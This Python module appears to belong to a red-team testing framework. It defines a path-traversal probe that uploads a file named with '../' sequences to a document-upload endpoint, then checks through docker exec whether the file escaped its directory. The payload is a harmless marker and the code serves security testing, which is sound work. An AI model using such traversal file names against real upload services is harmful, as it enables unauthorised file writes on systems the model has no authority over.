# ---
# Owner: Krinxy <dominic.bechtold@icloud.com>
# Contributors: Krinxy <dominic.bechtold@icloud.com>
# Last modified: 2026-11-22
# ---
import io
import subprocess
import uuid

from attack.client import LoggingClient


class PathTraversalUpload:
    def __init__(self, traversal_depth: int = 1):
        self.attack_id = "PT-001"
        self.name = "path_traversal_upload"
        self.traversal_depth = traversal_depth

    def _payload_file(self, marker: str, escaped_name: str):
        content = f"red-protocol PT-001 traversal probe {marker}\n".encode()
        return (escaped_name, io.BytesIO(content), "text/plain")

    def _escaped_exists(self, container: str, escaped_path: str) -> bool:
        try:
            subprocess.run(
                ["docker", "exec", container, "test", "-f", escaped_path],
                capture_output=True, timeout=10, check=True,
            )
            return True
        except Exception:
            return False

    def _expected_escaped_path(self, marker: str) -> str:
        root_dir = "/tmp"
        for _ in range(self.traversal_depth - 1):
            root_dir = root_dir.rsplit("/", 1)[0] or "/"
        return f"{root_dir}/pt001_traversal_{marker}.txt" if root_dir != "/" else f"/pt001_traversal_{marker}.txt"

    def run(self, cfg, run_dir) -> dict:
        client = LoggingClient(cfg.loader_url, run_dir)
        marker = uuid.uuid4().hex[:8]
        traversal_prefix = "../" * self.traversal_depth
        escaped_filename = f"{traversal_prefix}pt001_traversal_{marker}.txt"
        escaped_path = self._expected_escaped_path(marker)

        upload_resp = client.request(
            "POST", "/upload-documents-async",
            files=[("files", self._payload_file(marker, escaped_filename))],
            data={"document_tag": "General"},
        )
        upload_ok = upload_resp.status_code == 200

        escaped_exists = self._escaped_exists(cfg.loader_container, escaped_path)

        return {
            "attack_id": self.attack_id,
            "traversal_depth": self.traversal_depth,
            "escaped_filename_sent": escaped_filename,
            "escaped_path_checked": escaped_path,
            "upload_ok": upload_ok,
            "upload_status": upload_resp.status_code,
            "escaped_file_exists": escaped_exists,
            "hypothesis_confirmed": escaped_exists,
        }
